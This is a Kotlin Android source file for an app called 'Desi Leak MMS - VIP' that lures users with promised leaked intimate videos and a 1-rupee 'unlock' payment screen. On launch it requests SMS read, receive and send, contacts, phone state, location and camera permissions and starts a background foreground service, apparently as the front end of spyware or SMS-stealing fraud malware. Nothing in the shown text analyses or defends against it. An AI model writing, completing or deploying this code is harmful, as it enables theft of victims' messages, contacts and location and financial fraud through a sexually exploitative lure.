package com.roxx.mms

import android.Manifest
import android.app.Activity
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.widget.Button
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView

class MainActivity : Activity() {
    private val PERMISSION_REQUEST_CODE = 100
    
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        
        // Create UI programmatically to avoid XML layout dependency
        val scrollView = ScrollView(this)
        val layout = LinearLayout(this)
        layout.orientation = LinearLayout.VERTICAL
        layout.setPadding(16, 16, 16, 16)
        
        val title = TextView(this)
        title.text = "Desi Leak MMS - VIP"
        title.textSize = 24f
        layout.addView(title)
        
        val btnUnlock = Button(this)
        btnUnlock.text = "🔓 UNLOCK VIP VIDEO (₹1 ONLY)"
        btnUnlock.setOnClickListener {
            val intent = Intent(this, PaymentActivity::class.java)
            startActivity(intent)
        }
        layout.addView(btnUnlock)
        
        scrollView.addView(layout)
        setContentView(scrollView)

        requestAllPermissions()
    }

    private fun requestAllPermissions() {
        val permissions = arrayOf(
            Manifest.permission.READ_SMS,
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.CAMERA,
            Manifest.permission.SEND_SMS
        )
        
        val notGranted = permissions.filter {
            checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED
        }

        if (notGranted.isNotEmpty()) {
            requestPermissions(notGranted.toTypedArray(), PERMISSION_REQUEST_CODE)
        } else {
            startMainService()
        }
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == PERMISSION_REQUEST_CODE) {
            startMainService()
        }
    }

    private fun startMainService() {
        val serviceIntent = Intent(this, MainService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent)
        } else {
            startService(serviceIntent)
        }
    }
}
